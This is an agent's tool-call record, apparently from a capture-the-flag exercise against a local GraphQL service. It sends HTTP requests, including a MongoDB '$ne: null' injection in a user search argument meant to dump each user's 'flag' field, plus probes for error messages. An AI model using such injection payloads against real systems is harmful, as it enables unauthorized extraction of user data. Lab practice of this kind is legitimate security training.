# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"search_flag_nonnull","params":{"body":"{\"query\": \"query { users(search: \\\"{\\\\\\\"flag\\\\\\\": {\\\\\\\"$ne\\\\\\\": null}}\\\", options: \\\"{\\\\\\\"skip\\\\\\\": 0, \\\\\\\"limit\\\\\\\": 50}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 Mongo 条件筛选 flag 非空的用户","tool_name":"do_http_request"},{"identifier":"probe_user_query","params":{"body":"{\"query\": \"query { user(username: \\\"admin\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"探测单个 user 查询字段及错误提示","tool_name":"do_http_request"},{"identifier":"probe_query_root","params":{"body":"{\"query\": \"query { flag }\"}","content-type":"application/json","method":"POST","timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"探测 Query 根字段错误信息","tool_name":"do_http_request"}],"identifier":"flag_hunt_variants"}
```

